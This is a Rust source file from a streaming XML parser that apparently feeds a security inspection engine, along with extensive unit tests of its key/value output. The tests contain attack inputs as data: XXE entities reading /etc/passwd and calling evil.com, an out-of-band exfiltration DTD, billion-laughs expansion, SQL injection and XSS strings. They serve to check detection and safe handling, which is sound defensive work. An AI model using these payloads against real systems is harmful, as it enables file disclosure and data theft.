    /// The parse only starts with the byte that follows the first four (five,
    /// if one of them is a question mark), so a document of exactly that length
    /// is never read, as in the original.
    fn push(&mut self, data: &[u8], receiver: &mut dyn Receiver) -> usize {
        if data.is_empty() {
            if let Some(sax) = &mut self.sax {
                let rejected = sax.parse_chunk(&[], true, &mut self.handlers, receiver);
                if rejected || self.handlers.failed {
                    self.state = State::Error;
                }
                if rejected {
                    return usize::MAX;
                }
            }
            return self.buf.len();
        }
        let mut expected_buffer_len = FIRST_BUFFER_SIZE - 1;
        let mut i = 0;
        while i < data.len() {
            match self.state {
                State::Start | State::AccumulateFirstBytes => {
                    self.state = State::AccumulateFirstBytes;
                    self.buf.push(data[i]);
                    if data[i] == b'?' {
                        expected_buffer_len = FIRST_BUFFER_SIZE;
                    }
                    // The original compares for equality and overruns its
                    // buffer when the count is stepped over between two calls.
                    if self.buf.len() >= expected_buffer_len {
                        self.state = State::StartParsing;
                    }
                }
                State::StartParsing | State::Parsing => {
                    self.state = State::Parsing;
                    let sax = self.sax.get_or_insert_with(|| Sax::new(&self.buf));
                    if sax.parse_chunk(&data[i..], false, &mut self.handlers, receiver) {
                        self.state = State::Error;
                        return 0;
                    }
                    if self.handlers.failed {
                        self.state = State::Error;
                    }
                    i = data.len() - 1;
                }
                State::Error => return 0,
            }
            i += 1;
        }
        i
    }

    fn finish(&mut self, receiver: &mut dyn Receiver) {
        self.push(&[], receiver);
    }

    fn name(&self) -> &'static str {
        "ParserXML"
    }

    fn error(&self) -> bool {
        self.state == State::Error
    }

    fn depth(&self) -> usize {
        self.handlers.key.nesting()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // The expectations are what the original reports: ParserXML.cc was built
    // against libxml2 2.9.13 with a receiver that writes down every pair, and
    // run on each of these documents.

    /// A document, the pairs it reports as `key=value`, and whether the parser
    /// gives up on it.
    type Case = (&'static [u8], &'static [&'static [u8]], bool);

    /// Writes down the pairs as `key=value`.
    #[derive(Default)]
    struct Seen(Vec<Vec<u8>>);

    impl Receiver for Seen {
        fn on_kv(&mut self, key: &[u8], value: &[u8], flags: u32, parser_depth: usize) -> i32 {
            // none of the values is long enough to arrive in pieces
            assert_eq!((flags, parser_depth), (F_BOTH, 3));
            self.0.push([key, b"=", value].concat());
            0
        }
    }

    fn parse(pieces: &[&[u8]]) -> (Vec<Vec<u8>>, bool) {
        let (mut parser, mut seen) = (ParserXml::new(3), Seen::default());
        // an empty piece would stand for the end of the input
        for piece in pieces.iter().filter(|piece| !piece.is_empty()) {
            parser.push(piece, &mut seen);
        }
        parser.finish(&mut seen);
        (seen.0, parser.error())
    }

    fn pairs(expected: &[&[u8]]) -> Vec<Vec<u8>> {
        expected.iter().map(|pair| pair.to_vec()).collect()
    }

    fn check(cases: &[Case]) {
        for &(input, expected, error) in cases {
            assert_eq!(parse(&[input]), (pairs(expected), error), "{}", String::from_utf8_lossy(input));
        }
    }

    /// Whole, byte by byte, and in pieces of seven bytes: the same each time.
    fn check_in_pieces(cases: &[Case]) {
        check(cases);
        for &(input, expected, error) in cases {
            for size in [1, 7] {
                let pieces: Vec<&[u8]> = input.chunks(size).collect();
                assert_eq!(parse(&pieces), (pairs(expected), error), "{} in pieces of {size}", String::from_utf8_lossy(input));
            }
        }
    }

    /// A long text is handed on in pieces, the first of them marked as such.
    #[test]
    fn long_text() {
        use crate::parser::{Recorder, F_FIRST, F_LAST};
        let (mut parser, mut seen) = (ParserXml::new(3), Recorder::default());
        let document = [b"<a>".as_slice(), &b"word ".repeat(8000), b"</a>"].concat();
        assert_eq!(parser.push(&document, &mut seen), document.len());
        parser.finish(&mut seen);
        let shape: Vec<(&str, usize, u32)> = seen.pairs.iter().map(|pair| (pair.0.as_str(), pair.1.len(), pair.2)).collect();
        // only the blank at the very end is trimmed
        assert_eq!(shape, [("a", 39999, F_FIRST), ("a", 0, F_LAST)]);
        assert!(!parser.error());
    }

    #[test]
    fn name_and_depth() {
        let (mut parser, mut seen) = (ParserXml::new(3), Seen::default());
        assert_eq!(parser.name(), "ParserXML");
        assert_eq!(parser.push(b"<a><b>", &mut seen), 6);
        assert_eq!(parser.depth(), 2);
        assert_eq!(parser.push(b"t</b>", &mut seen), 5);
        assert_eq!(parser.depth(), 1);
        // once it has failed, nothing more is taken
        assert_eq!(parser.push(b"</c>", &mut seen), 0);
        assert!(parser.error());
        assert_eq!(parser.push(b"<d/>", &mut seen), 0);
    }

    /// Element text is reported under the path of element names; an element that
    /// only wraps others is not.
    #[test]
    fn elements_and_text() {
        check_in_pieces(&[
            (b"<a>text</a>", &[b"a=text"], false),
            (b"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<root>\n  <name>john</name>\n  <age>21</age>\n</root>\n", &[b"root.name=john", b"root.age=21"], false),
            (b"<a><b>1</b><c>2</c></a>", &[b"a.b=1", b"a.c=2"], false),
            (b"<a>sta<b>zzz</b>rt</a>", &[b"a.b=zzz", b"a=start"], false),
            (b"<a/>", &[], false),
            (b"<a></a>", &[b"a="], false),
            (b"<a><b/></a>", &[b"a.b="], false),
            (b"<a><b><c><d>deep</d></c></b></a>", &[b"a.b.c.d=deep"], false),
            (b"<a>1<b/>2<b/>3</a>", &[b"a.b=", b"a.b=", b"a=123"], false),
            (b"<a>  padded  </a>", &[b"a=padded"], false),
            (b"<a>\n  line1\n  line2\n</a>", &[b"a=line1\n  line2"], false),
            (b"<a>\r\nline1\r\nline2\r\n</a>", &[b"a=line1line2"], false),
            (b"<a> <b>x</b> </a>", &[b"a.b=x"], false),
            (b"<a>caf\xc3\xa9 au lait</a>", &[b"a=caf\xc3\xa9 au lait"], false),
            (b"<a>select * from users where id=1 or 1=1--</a>", &[b"a=select * from users where id=1 or 1=1--"], false),
            (b"<a>a>b \"q\" 's'</a>", &[b"a=a>b \"q\" 's'"], false),
        ]);
    }

    /// Attributes are reported when the start tag is read, before the text of the
    /// element.
    #[test]
    fn attributes() {
        check_in_pieces(&[
            (b"<a x=\"1\" y='2'>t</a>", &[b"a.x=1", b"a.y=2", b"a=t"], false),
            (b"<a x=\"1\"/>", &[b"a.x=1", b"a="], false),
            (b"<a><b x=\"1\"><c y=\"2\"/></b></a>", &[b"a.b.x=1", b"a.b.c.y=2", b"a.b.c="], false),
            (b"<a x=\"\">t</a>", &[b"a.x=", b"a=t"], false),
            (b"<a x=\"  sp  aced  \">t</a>", &[b"a.x=  sp  aced  ", b"a=t"], false),
            (b"<a x=\"tab\there\nnl\">t</a>", &[b"a.x=tab here nl", b"a=t"], false),
            (b"<a x=\"a>b\" y='a\"b'>t</a>", &[b"a.x=a>b", b"a.y=a\"b", b"a=t"], false),
            (b"<a x = \"1\" >t</a >", &[b"a.x=1", b"a=t"], false),
            (b"<a x=\"javascript:alert(1)\" onclick=\"evil()\">t</a>", &[b"a.x=javascript:alert(1)", b"a.onclick=evil()", b"a=t"], false),
            (b"<a x=\"caf\xc3\xa9\">t</a>", &[b"a.x=caf\xc3\xa9", b"a=t"], false),
        ]);
    }

    /// Prefixes are left out of the key, and namespace declarations are not
    /// attributes.
    #[test]
    fn namespaces() {
        check_in_pieces(&[
            (b"<ns:a xmlns:ns=\"http://x/\" ns:attr=\"v\"><ns:b>t</ns:b></ns:a>", &[b"a.attr=v", b"a.b=t"], false),
            (b"<a xmlns=\"http://default/\"><b>t</b></a>", &[b"a.b=t"], false),
            (b"<a xmlns:p=\"u\" p:x=\"1\" x=\"2\">t</a>", &[b"a.x=1", b"a.x=2", b"a=t"], false),
            (b"<a xml:lang=\"en\"> t </a>", &[b"a.lang=en", b"a=t"], false),
            (b"<a:b>t</a:b>", &[b"b=t"], false),
            (b"<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Header/><soap:Body><m:GetUser xmlns:m=\"http://x/\"><m:Id>1' OR '1'='1</m:Id></m:GetUser></soap:Body></soap:Envelope>", &[b"Envelope.Header=", b"Envelope.Body.GetUser.Id=1' OR '1'='1"], false),
        ]);
    }

    /// CDATA is text; comments and processing instructions are not reported.
    #[test]
    fn cdata_comments_and_instructions() {
        check_in_pieces(&[
            (b"<a><![CDATA[<script>alert(1)</script>]]></a>", &[b"a=<script>alert(1)</script>"], false),
            (b"<a>x<![CDATA[ y ]]>z</a>", &[b"a=xyz"], false),
            (b"<a><![CDATA[]]></a>", &[b"a="], false),
            (b"<a><![CDATA[ ]]]]><![CDATA[> ]]></a>", &[b"a=]]>"], false),
            (b"<a><![CDATA[x]]>&amp;<![CDATA[y]]></a>", &[b"a=x&y"], false),
            (b"<a><!-- comment ' or 1=1 -->t</a>", &[b"a=t"], false),
            (b"<!-- c --><a>t</a><!-- d -->", &[b"a=t"], false),
            (b"<a><?pi data?>t</a>", &[b"a=t"], false),
            (b"<?pi data?><a>t</a>", &[b"a=t"], false),
            (b"<a><!----></a>", &[b"a="], false),
        ]);
    }

    /// Text is cut at every reference and each piece is trimmed; an ampersand in an
    /// attribute stays a reference; an entity that is not predefined adds nothing.
    #[test]
    fn references() {
        check_in_pieces(&[
            (b"<a>&lt;script&gt; &amp; &quot;x&quot; &apos;y&apos;</a>", &[b"a=<script>&\"x\"'y'"], false),
            (b"<a>a &amp; b</a>", &[b"a=a&b"], false),
            (b"<a>&#60;&#x3c;&#x41;</a>", &[b"a=<<A"], false),
            (b"<a x=\"&lt;&amp;&#60;&#x41;&quot;\"/>", &[b"a.x=<&#38;<A\"", b"a="], false),
            (b"<a x=\"a&amp;b\">a&amp;b</a>", &[b"a.x=a&#38;b", b"a=a&b"], false),
            (b"<a>&undefined;</a>", &[b"a="], false),
            (b"<a x=\"&undefined;\"/>", &[b"a.x=", b"a="], false),
            (b"<a>x&#32;y</a>", &[b"a=xy"], false),
            (b"<a>&#x26;lt;</a>", &[b"a=&lt;"], false),
            (b"<a x=\"&#10;&#9;&#13;\">t</a>", &[b"a.x=\n\t\r", b"a=t"], false),
            (b"<a>x&nbsp;y</a>", &[b"a=xy"], false),
        ]);
    }

    /// A document type declaration is read but not reported; entities it declares
    /// are never expanded, and default attribute values are added.
    #[test]
    fn document_type() {
        check_in_pieces(&[
            (b"<!DOCTYPE a><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!ELEMENT a (#PCDATA)>]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!ELEMENT a (b, (c | d)*, e?)>]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!ENTITY e \"value\">]><a>&e;</a>", &[b"a="], false),
            (b"<!DOCTYPE a [<!ENTITY e \"value\">]><a x=\"&e;\">t</a>", &[b"a.x=", b"a=t"], false),
            (b"<!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;&lol;\"><!ENTITY lol3 \"&lol2;&lol2;\">]><lolz>&lol3;</lolz>", &[b"lolz="], false),
            (b"<!DOCTYPE a [<!ENTITY e \"<b>x</b>\">]><a>&e;</a>", &[b"a="], false),
            (b"<!DOCTYPE a [<!ATTLIST a x CDATA \"def\">]><a>t</a>", &[b"a.x=def", b"a=t"], false),
            (b"<!DOCTYPE a [<!ATTLIST a x CDATA \"def\" y NMTOKENS #IMPLIED>]><a y=\"  p   q  \">t</a>", &[b"a.y=p q", b"a.x=def", b"a=t"], false),
            (b"<!DOCTYPE a [<!NOTATION n SYSTEM \"x\">]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!NOTATION n PUBLIC \"p\">]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!NOTATION n SYSTEM \">\">]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!-- c --><?pi x?>]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [ ]><a>t</a>", &[b"a=t"], false),
        ]);
    }

    /// Every entity declared with a system identifier is reported as the marker,
    /// under the key of the place it is declared at, whether it is used or not.
    #[test]
    fn external_entities() {
        check_in_pieces(&[
            (b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="], false),
            (b"<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]><foo>&xxe;</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="], false),
            (b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://evil.com/x.dtd\">]><foo>t</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo=t"], false),
            (b"<!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://evil.com/x.dtd\"> %xxe;]><foo>t</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo=t"], false),
            (b"<!DOCTYPE foo [<!ENTITY xxe PUBLIC \"-//W3C//TEXT x//EN\" \"http://evil.com/x.dtd\">]><foo>&xxe;</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="], false),
            (b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"php://filter/read=convert.base64-encode/resource=/etc/passwd\">]><foo>&xxe;</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="], false),
            (b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"expect://id\">]><foo>&xxe;</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="], false),
            (b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///c:/boot.ini'>]><foo>&xxe;</foo>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="], false),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\"><!ENTITY f SYSTEM \"y\">]><a>&e;&f;</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a="], false),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"\">]><a>&e;</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a="], false),
            (b"<!DOCTYPE a [<!ENTITY\ne\nSYSTEM\n\"x\"\n>]><a>&e;</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a="], false),
            (b"<?xml version=\"1.0\" standalone=\"yes\"?><!DOCTYPE a [<!ENTITY e SYSTEM \"x\">]><a>&e;</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a="], false),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\">]>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f"], true),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\">]><a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f"], true),
        ]);
    }

    /// Every entity declared with a system identifier is reported as the marker,
    /// under the key of the place it is declared at, whether it is used or not.
    /// These come out differently when cut into pieces.
    #[test]
    fn external_entities_whole() {
        check(&[
            (b"<!DOCTYPE a [<!ENTITY % file SYSTEM \"file:///etc/passwd\"><!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM 'http://x/?%file;'>\">%eval;%exfil;]><a>t</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a=t"], true),
        ]);
    }

    /// Not reported: an external subset, an unparsed entity, a parameter entity
    /// whose system identifier is no URI, and a declaration that is never finished.
    #[test]
    fn external_entities_not_reported() {
        check_in_pieces(&[
            (b"<!DOCTYPE foo SYSTEM \"http://evil.com/x.dtd\"><foo>t</foo>", &[b"foo=t"], false),
            (b"<!DOCTYPE foo PUBLIC \"pub\" \"http://evil.com/x.dtd\"><foo>t</foo>", &[b"foo=t"], false),
            (b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\" NDATA n>]><foo>t</foo>", &[b"foo=t"], false),
            (b"<!DOCTYPE a [<!ENTITY % e SYSTEM \"a b\">]><a>t</a>", &[b"a=t"], false),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"a b\">]><a>t</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a=t"], false),
            (b"<!DOCTYPE a [<!ENTITY e system \"x\">]><a>&e;</a>", &[], true),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\">", &[], true),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\"", &[], true),
            (b"<a><!DOCTYPE b [<!ENTITY e SYSTEM \"x\">]>t</a>", &[], true),
            (b"<a>t</a><!DOCTYPE b [<!ENTITY e SYSTEM \"x\">]>", &[b"a=t"], true),
        ]);
    }

    /// Not reported: an external subset, an unparsed entity, a parameter entity
    /// whose system identifier is no URI, and a declaration that is never finished.
    /// These come out differently when cut into pieces.
    #[test]
    fn external_entities_not_reported_whole() {
        check(&[
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x#frag\">]><a>&e;</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a="], false),
            (b"<!DOCTYPE a [<!ENTITY e PUBLIC \"p\">]><a>&e;</a>", &[b"a="], false),
        ]);
    }

    /// An element named script, in any case and with any prefix, makes the parser
    /// fail; what it holds is still reported.
    #[test]
    fn script_elements_fail() {
        check_in_pieces(&[
            (b"<a script=\"1\">t</a>", &[b"a.script=1", b"a=t"], false),
        ]);
    }

    /// An element named script, in any case and with any prefix, makes the parser
    /// fail; what it holds is still reported. These come out differently when cut
    /// into pieces.
    #[test]
    fn script_elements_fail_whole() {
        check(&[
            (b"<script>alert(1)</script>", &[b"script=alert(1)"], true),
            (b"<a><SCRIPT>x</SCRIPT></a>", &[b"a.SCRIPT=x"], true),
            (b"<a><x:script xmlns:x=\"u\">x</x:script></a>", &[b"a.script=x"], true),
        ]);
    }

    /// A document that is not well formed fails; what is reported of it is what
    /// libxml2 still hands on in recovery mode.
    #[test]
    fn not_well_formed() {
        check_in_pieces(&[
            (b"<a><b>t</a>", &[b"a.b=t"], true),
            (b"<a><b>t</b>", &[b"a.b=t"], true),
            (b"<a>text", &[], true),
            (b"<a x=\"1", &[b"a.x=1"], true),
            (b"<a>t</b>", &[b"a=t"], true),
            (b"<a>t</a><b>u</b>", &[b"a=t"], true),
            (b"<a>t</a>trailing", &[b"a=t"], true),
            (b"text<a>t</a>", &[], true),
            (b"<a>1 < 2</a>", &[], true),
            (b"<a>a & b</a>", &[b"a=ab"], true),
            (b"<a>a &amp b</a>", &[b"a=ab"], true),
            (b"<a><![CDATA[unterminated</a>", &[], true),
            (b"<a><!-- unterminated</a>", &[], true),
            (b"<a><!-- a -- b ---></a>", &[], true),
            (b"<a x=\"<\">t</a>", &[b"a.x="], true),
            (b"</a><b>", &[], true),
            (b"<a><></a>", &[], true),
            (b"< a>t</a>", &[], true),
            (b"<1a>t</1a>", &[], true),
            (b"<a><![CDATA[ctl\x01byte]]></a>", &[], true),
            (b"<a><![CDATA[bad \xff byte]]></a>", &[], true),
            (b"<a>t</a-></a>", &[b"a=t"], true),
            (b"<!DOCTYPE a [garbage]><a>t</a>", &[], true),
            (b"<!DOCTYPE a [<!ELEMENT a (#PCDTA)>]><a>t</a>", &[], true),
            (b"<!DOCTYPE a [<!ELEMENT a (b, c | d)>]><a>t</a>", &[], true),
            (b"<!DOCTYPE a [<!NOTATION n SYSTM \"x\">]><a>t</a>", &[], true),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\">]]><a>t</a>", &[], true),
        ]);
    }

    /// A document that is not well formed fails; what is reported of it is what
    /// libxml2 still hands on in recovery mode. These come out differently when cut
    /// into pieces.
    #[test]
    fn not_well_formed_whole() {
        check(&[
            (b"<a x=1>t</a>", &[b"a=1>t"], true),
            (b"<a x>t</a>", &[b"a=t"], true),
            (b"<a x=\"1\" x=\"2\">t</a>", &[b"a.x=1", b"a.x=2", b"a=t"], true),
            (b"<a x=\"1\"y=\"2\">t</a>", &[b"a.x=1", b"a=y=\"2\">t"], true),
            (b"<a>&#xZZ;</a>", &[b"a=ZZ;"], true),
            (b"<a>&#0;</a>", &[b"a="], true),
            (b"<a>]]></a>", &[b"a=]>"], true),
            (b"<a><!-- a -- b --></a>", &[b"a="], true),
            (b"<a>ctl\x01byte</a>", &[b"a=ctlbyte"], true),
            (b"<!DOCTYPE a [<!ENTITY e \"a&#8;b\">]><a>t</a>", &[b"a=t"], true),
            (b"<!DOCTYPE a [<!ENTITY e \"100%\">]><a>t</a>", &[b"a=t"], true),
            (b"<!DOCTYPE a [<!ENTITYe SYSTEM \"x\">]><a>&e;</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a="], false),
        ]);
    }

    /// A second XML declaration and a reference to an entity that is not declared
    /// do not make the parser fail, as long as no other error follows them.
    #[test]
    fn overlooked_errors() {
        check_in_pieces(&[
            (b"<?xml version=\"1.0\"?><?xml version=\"1.0\"?><a>t</a>", &[b"a=t"], false),
            (b"<a><?xml version=\"1.0\"?>t</a>", &[b"a=t"], false),
            (b"<a>&nobody;</a>", &[b"a="], false),
            (b"<a>&nobody;<b></a>", &[b"a.b="], true),
        ]);
    }

    /// A second XML declaration and a reference to an entity that is not declared
    /// do not make the parser fail, as long as no other error follows them. These
    /// come out differently when cut into pieces.
    #[test]
    fn overlooked_errors_whole() {
        check(&[
            (b"  <?xml version=\"1.0\"?><a>t</a>", &[b"a=t"], false),
        ]);
    }

    /// The encoding that the declaration names is converted from; one that is not
    /// known ends the parse.
    #[test]
    fn declaration_and_encodings() {
        check_in_pieces(&[
            (b"<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><a x=\"\xe9\">t\xe9</a>", &[b"a.x=\xc3\xa9", b"a=t\xc3\xa9"], false),
            (b"<?xml version=\"1.0\" encoding=\"iso8859_1\"?><a>t\xe9\x80</a>", &[b"a=t\xc3\xa9\xc2\x80"], false),
            (b"<?xml version=\"1.0\" encoding=\"windows-1252\"?><a x=\"\x93q\x94\">t\xe9\x80\x81\x9f</a>", &[b"a.x=\xe2\x80\x9cq\xe2\x80\x9d", b"a=t\xc3\xa9\xe2\x82\xac\xc2\x81\xc5\xb8"], false),
            (b"<?xml version=\"1.0\" encoding=\"CP1252\" standalone=\"yes\"?><a>\x8a</a>", &[b"a=\xc5\xa0"], false),
            (b"<?xml version=\"1.0\" encoding=\"US-ASCII\"?><a>t</a>", &[b"a=t"], false),
            (b"<?xml version='1.0' encoding='UTF-8' standalone='no'?><a>t\xc3\xa9</a>", &[b"a=t\xc3\xa9"], false),
            // Not as libxml2, on purpose: it refuses a name it cannot convert, which
            // would leave the document to be scanned as raw text. See `hides_ascii`.
            (b"<?xml version=\"1.0\" encoding=\"bogus\"?><a>t</a>", &[b"a=t"], false),
            (b"<?xml version=\"1.0\" encoding=\"Shift_JIS\"?><a>t</a>", &[b"a=t"], false),
            (b"<?xml version=\"1.0\" encoding=\"UTF-7\"?><a>t</a>", &[], true),
            (b"<?xml version=\"1.0\" encoding=\"IBM037\"?><a>t</a>", &[], true),
            (b"<?xml version=\"1.1\"?><a>t</a>", &[b"a=t"], false),
            (b"<?xml?><a>t</a>", &[b"a=t"], false),
            (b"<?XML version=\"1.0\"?><a>t</a>", &[b"a=t"], false),
            (b"\xef\xbb\xbf<a>t</a>", &[b"a=t"], false),
            (b"\xff\xfe<\x00a\x00>\x00t\x00<\x00/\x00a\x00>\x00", &[b"a=t"], false),
            (b"\xfe\xff\x00<\x00a\x00>\x00t\x00<\x00/\x00a\x00>", &[b"a=t"], false),
        ]);
    }

    /// The encoding that the declaration names is converted from; one that is not
    /// known ends the parse. These come out differently when cut into pieces.
    #[test]
    fn declaration_and_encodings_whole() {
        check(&[
            (b"<?xml version=\"1.0\" encoding=\"utf-16\"?><a>t</a>", &[b"a=t"], true),
            (b"<?xml version=\"2.0\"?><a>t</a>", &[b"a=t"], true),
            (b"<?xml encoding=\"UTF-8\"?><a>t</a>", &[b"a=t"], true),
        ]);
    }

    /// A byte that is not UTF-8 is an error wherever it stands, and is handed on as
    /// it is. These come out differently when cut into pieces.
    #[test]
    fn bytes_that_are_not_utf8_whole() {
        check(&[
            (b"<a>bad \xff byte</a>", &[b"a=bad\xff byte"], true),
            (b"<a x=\"bad \xff\">t</a>", &[b"a.x=bad \xff", b"a=t"], true),
            (b"<a><\xffb/>t</a>", &[b"a.\xffb=", b"a=t"], true),
            (b"<a>t<?pi \xff?></a>", &[b"a=t"], true),
            (b"<a>t<!-- \xff --></a>", &[b"a=t"], true),
            (b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\xff\">]><a>t</a>", &[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a=t"], true),
        ]);
    }

    /// Nothing is read of a document of up to four bytes, which is no error.
    #[test]
    fn short_and_empty_input() {
        check_in_pieces(&[
            (b"", &[], false),
            (b" ", &[], false),
            (b"<", &[], false),
            (b"<a>", &[], false),
            (b"<a/>", &[], false),
            (b"<a/>\n", &[b"a="], false),
            (b"abcde", &[], true),
            (b"<?xml version=\"1.0\"?>", &[], true),
        ]);
    }

    /// Nothing is read of a document of up to four bytes, which is no error. These
    /// come out differently when cut into pieces.
    #[test]
    fn short_and_empty_input_whole() {
        check(&[
            (b"<?xml", &[], false),
        ]);
    }

    /// What a document cut at awkward places comes to. A text is only handed on
    /// once the tag after it has arrived, so its pieces are joined untrimmed.
    #[test]
    fn cut_into_pieces() {
        assert_eq!(parse(&[b"<a>he", b"llo wor", b"ld</a>"]), (pairs(&[b"a=hello world"]), false));
        assert_eq!(parse(&[b"<a>a &am", b"p; b</a>"]), (pairs(&[b"a=a&b"]), false));
        assert_eq!(parse(&[b"<a x=\"1", b"\" y=\"2\">t<", b"/a>"]), (pairs(&[b"a.x=1", b"a.y=2", b"a=t"]), false));
        assert_eq!(parse(&[b"<a><![CDA", b"TA[ x ]", b"]>t</a>"]), (pairs(&[b"a=xt"]), false));
        assert_eq!(parse(&[b"<a>line1\r", b"\nline2</a>"]), (pairs(&[b"a=line1line2"]), false));
        assert_eq!(parse(&[b"<!DOCTYPE foo [<!ENTITY xxe SYS", b"TEM \"file:///etc/passwd\">]", b"><foo>&xxe;</foo>"]), (pairs(&[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"foo="]), false));
        assert_eq!(parse(&[b"<!DOC", b"TYPE a [<!ENTITY e SYSTEM \"x\"><!-- ] ", b"> -->]><a>t</a>"]), (pairs(&[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a=t"]), false));
        assert_eq!(parse(&[b"<!DOCTYPE a [<!ENTITY e SYSTEM \"x\"><!-- c -", b"->]><a>t</a>"]), (pairs(&[b"=08a80340-06d3-11ea-9f87-0242ac11000f", b"a=t"]), false));
        assert_eq!(parse(&[b"<a>caf\xc3", b"\xa9</a>"]), (pairs(&[b"a=caf\xc3\xa9"]), false));
        assert_eq!(parse(&[b"<a>t</a", b">"]), (pairs(&[b"a=t"]), false));
        assert_eq!(parse(&[b"<a>", b"&l", b"t;script&gt;</a>"]), (pairs(&[b"a=<script>"]), false));
        assert_eq!(parse(&[b"<?xml version=\"1.0\"?", b"><a>t</a>"]), (pairs(&[b"a=t"]), false));
    }

    /// The first four bytes are held back, five if a question mark is among them.
    #[test]
    fn first_bytes() {
        assert_eq!(parse(&[b"<a>t", b"</a>"]), (pairs(&[b"a=t"]), false));
        assert_eq!(parse(&[b"<", b"a", b">", b"t", b"</a>"]), (pairs(&[b"a=t"]), false));
        assert_eq!(parse(&[b"<?xml", b" version=\"1.0\"?><a>t</a>"]), (pairs(&[b"a=t"]), false));
    }

    /// Not from a run of the original, which overruns its buffer of five bytes
    /// when a piece ends after four bytes with a question mark among them, and
    /// then reads nothing. Here the document is read.
    #[test]
    fn first_bytes_where_the_original_overruns() {
        assert_eq!(parse(&[b"<?xm", b"l version=\"1.0\"?><a>t</a>"]), (pairs(&[b"a=t"]), false));
    }
}
